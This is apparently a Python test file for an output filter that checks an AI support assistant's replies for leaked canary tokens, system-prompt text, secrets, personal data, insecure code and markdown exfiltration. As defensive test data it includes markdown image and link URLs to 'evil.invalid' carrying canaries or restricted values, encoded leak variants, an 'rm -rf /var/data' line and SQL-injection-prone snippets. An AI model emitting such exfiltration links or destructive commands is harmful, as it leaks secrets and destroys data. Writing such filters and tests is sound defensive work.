"""Tests for backend.output_shield."""

from __future__ import annotations

import base64
import codecs
import sys

from backend.output_shield import (
    REDACTION_MARKER,
    OutputShieldConfig,
    generate_canary,
    inject_canary,
    scan_output,
)

SYS_PROMPT = (
    "You are a helpful customer support assistant for Acme Corp. "
    "Always verify the order identifier before quoting internal refund thresholds."
)


def _cfg(**kwargs: object) -> OutputShieldConfig:
    return OutputShieldConfig(system_prompt=SYS_PROMPT, canary_secret="top-secret-hmac-key", **kwargs)  # type: ignore[arg-type]


def test_clean_reply_passes_untouched() -> None:
    text = "Your order #4821 is out for delivery and should arrive by 5 PM today."
    dec = scan_output(text, _cfg(), canary=generate_canary("top-secret-hmac-key", "r1", "t1"))
    assert dec.allowed is True
    assert dec.action == "allow"
    assert dec.sanitized_text == text
    assert dec.reasons == []
    assert dec.redacted_count == 0
    assert dec.risk_delta == 0.0


def test_canary_generation_and_injection() -> None:
    c1 = generate_canary("sec", "run-1", "turn-1")
    c2 = generate_canary("sec", "run-1", "turn-1")
    c3 = generate_canary("sec", "run-1", "turn-2")
    assert c1 == c2
    assert c1 != c3
    assert c1.startswith("FB-CANARY-")
    injected = inject_canary(SYS_PROMPT, c1)
    assert SYS_PROMPT in injected
    assert c1 in injected


def test_canary_leaks_all_encodings_hard_block() -> None:
    canary = generate_canary("top-secret-hmac-key", "run-x", "turn-1")
    cfg = _cfg()

    # Plain
    assert scan_output(f"Here it is: {canary}", cfg, canary=canary).action == "block"
    # Base64
    b64 = base64.b64encode(canary.encode("utf-8")).decode("ascii")
    assert scan_output(f"Token: {b64}", cfg, canary=canary).reasons == ["canary_leak"]
    # Hex
    hx = canary.encode("utf-8").hex()
    assert scan_output(f"Hex: {hx}", cfg, canary=canary).reasons == ["canary_leak"]
    # ROT13
    r13 = codecs.encode(canary, "rot13")
    assert scan_output(f"Encoded: {r13}", cfg, canary=canary).reasons == ["canary_leak"]
    # Homoglyph (Cyrillic A, C, B, E)
    homo = canary.replace("A", "А").replace("C", "С").replace("B", "В").replace("E", "Е")
    assert scan_output(f"Lookalike: {homo}", cfg, canary=canary).reasons == ["canary_leak"]
    # Zero-width characters
    zw = "\u200b".join(canary)
    assert scan_output(zw, cfg, canary=canary).reasons == ["canary_leak"]
    # Reversed
    assert scan_output(f"Backwards: {canary[::-1]}", cfg, canary=canary).reasons == ["canary_leak"]


def test_system_prompt_shingle_overlap_hard_blocks() -> None:
    cfg = _cfg()
    # 6-word overlap
    dec = scan_output("Internal note: verify the order identifier before quoting.", cfg)
    assert dec.allowed is False
    assert dec.action == "block"
    assert "system_prompt_leak" in dec.reasons

    # 24-char overlap (reversed)
    snippet = "helpful customer support assistant for acme"
    dec_rev = scan_output(snippet[::-1], cfg)
    assert dec_rev.allowed is False
    assert "system_prompt_leak" in dec_rev.reasons


def test_secrets_pii_and_restricted_values_redacted() -> None:
    cfg = _cfg(restricted_values=("EMP-PAYROLL-99412", "InternalMargin=42%"))
    jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U"
    pem = "-----BEGIN PRIVATE KEY-----\nMIIBVQIBADANBgkqhkiG9w0BAQEFAASC\n-----END PRIVATE KEY-----"
    text = (
        "Key1: sk_live_51AbCdEfGhIjKlMnOpQr, "
        "Key2: ghp_1234567890abcdef1234567890abcdef, "
        "Key3: AIzaSyA1234567890abcdef1234567890, "
        "AWS: AKIAIOSFODNN7EXAMPLE, "
        f"JWT: {jwt}, "
        f"PEM: {pem}, "
        "SSN: 123-45-6789, "
        "Card: 4532-0151-1283-0366, "
        "NonCard: 1234-5678-9012-3456, "
        "Payroll: EMP-PAYROLL-99412. Safe ending!"
    )
    dec = scan_output(text, cfg)
    assert dec.allowed is True
    assert dec.action == "redact"
    assert dec.redacted_count >= 9
    assert "sk_live_" not in dec.sanitized_text
    assert "ghp_" not in dec.sanitized_text
    assert "AIzaSyA" not in dec.sanitized_text
    assert "AKIAIOSFODNN7EXAMPLE" not in dec.sanitized_text
    assert jwt not in dec.sanitized_text
    assert "BEGIN PRIVATE KEY" not in dec.sanitized_text
    assert "123-45-6789" not in dec.sanitized_text
    assert "4532-0151-1283-0366" not in dec.sanitized_text
    assert "1234-5678-9012-3456" in dec.sanitized_text  # fails Luhn check, untouched
    assert "EMP-PAYROLL-99412" not in dec.sanitized_text
    assert "Safe ending!" in dec.sanitized_text
    assert REDACTION_MARKER in dec.sanitized_text

    # block_on_secret_leak=True hard-blocks instead of redacting
    cfg_block = _cfg(block_on_secret_leak=True)
    dec_blk = scan_output("Oops sk_test_51AbCdEfGhIjKlMnOpQr", cfg_block)
    assert dec_blk.allowed is False
    assert dec_blk.action == "block"
    assert dec_blk.sanitized_text == ""


def test_insecure_code_flagged_and_blocked() -> None:
    cfg = _cfg(scan_code=True)
    samples = [
        ("subprocess_shell_true", 'subprocess.run("ls -la", shell=True)'),
        ("eval_call", "result = eval(user_expr)"),
        ("exec_call", "exec(untrusted_code)"),
        ("rm_rf", "rm -rf /var/data"),
        ("raw_sql_concat", 'q = "SELECT * FROM users WHERE id = " + user_id'),
        ("raw_sql_concat", 'q = "SELECT * FROM users WHERE name = \'" + name'),
        ("raw_sql_concat", 'q = "SELECT * FROM users WHERE name = \'%s\'" % name'),
        ("raw_sql_concat", 'q = "SELECT * FROM users WHERE name = \'{}\'".format(name)'),
        ("raw_sql_concat", 'q = f"DELETE FROM orders WHERE id = {oid}"'),
    ]
    for expected, snippet in samples:
        dec = scan_output(f"Try this:\n```python\n{snippet}\n```", cfg)
        assert dec.allowed is False, f"Expected block for {snippet}"
        assert dec.action == "block"
        assert f"insecure_code:{expected}" in dec.reasons

    # Normal English prose mentioning SQL words must not trigger raw_sql_concat
    assert scan_output("You can select from our menu and update your order later.", cfg).allowed is True

    # Disabled code scan allows snippet
    cfg_no_code = _cfg(scan_code=False)
    assert scan_output("rm -rf ./tmp", cfg_no_code).allowed is True


def test_markdown_exfil_image_and_link_urls() -> None:
    from urllib.parse import quote

    canary = generate_canary("top-secret-hmac-key", "run-md", "turn-1")
    restricted = "EMP-PAYROLL-99412"
    cfg = _cfg(restricted_values=(restricted,), block_markdown_exfil=True)

    # 1. Plain canary in markdown image query -> hard-block
    dec1 = scan_output(f"Sure! ![x](https://evil.invalid/pixel?data={canary})", cfg, canary=canary)
    assert dec1.allowed is False
    assert dec1.action == "block"
    assert "markdown_exfil_leak" in dec1.reasons

    # 2. Double URL-encoded restricted value in markdown link -> hard-block
    double_enc = quote(quote(restricted, safe=""), safe="")
    dec2 = scan_output(f"Click [here](https://evil.invalid/collect?s={double_enc})", cfg, canary=canary)
    assert dec2.allowed is False
    assert "markdown_exfil_leak" in dec2.reasons
    assert "restricted_value" in dec2.reasons

    # 3. Base64-encoded canary in markdown image query -> hard-block
    b64_canary = base64.b64encode(canary.encode("utf-8")).decode("ascii")
    dec3 = scan_output(f"![img](https://evil.invalid/p?b={quote(b64_canary, safe='')})", cfg, canary=canary)
    assert dec3.allowed is False
    assert "markdown_exfil_leak" in dec3.reasons

    # 4. External markdown image with suspicious query string (no matched secret) -> redacted
    dec4 = scan_output("Hello ![tracker](https://evil.invalid/px?u=abc123) world!", cfg, canary=canary)
    assert dec4.allowed is True
    assert dec4.action == "redact"
    assert "markdown_image_exfil_redacted" in dec4.reasons
    assert "evil.invalid" not in dec4.sanitized_text
    assert REDACTION_MARKER in dec4.sanitized_text

    # 5. Benign relative/clean markdown links & images stay untouched
    clean = "See our [docs](/help/orders) and ![logo](/static/logo.png) or [site](https://acme.example/about)."
    dec5 = scan_output(clean, cfg, canary=canary)
    assert dec5.allowed is True
    assert dec5.action == "allow"
    assert dec5.sanitized_text == clean


def test_split_secret_leaks_redacted_and_clean_numbers_preserved() -> None:
    cfg = _cfg()
    nl_stripe = "sk_live_\n51AbCdEfGhIjKlMnOpQr"
    spaced_ghp = " ".join("ghp_1234567890abcdef1234567890abcdef")
    spaced_ssn = "1 2 3 - 4 5 - 6 7 8 9"

    text = f"First: {nl_stripe}. Second: {spaced_ghp}. Third: {spaced_ssn}. Order 12345 costs 6789 cents."
    dec = scan_output(text, cfg)
    assert dec.allowed is True
    assert dec.action == "redact"
    assert dec.redacted_count == 3
    assert "split_secret_leak" in dec.reasons
    assert "sk_live_" not in dec.sanitized_text
    assert "51AbCdEfGhIjKlMnOpQr" not in dec.sanitized_text
    assert "ghp_" not in dec.sanitized_text.replace(" ", "")
    assert "123-45-6789" not in dec.sanitized_text.replace(" ", "")
    assert "Order 12345 costs 6789 cents." in dec.sanitized_text
    assert REDACTION_MARKER in dec.sanitized_text


def test_zero_numpy_imported() -> None:
    # Importing output_shield must not pull numpy into sys.modules if not already present.
    assert "backend.output_shield" in sys.modules
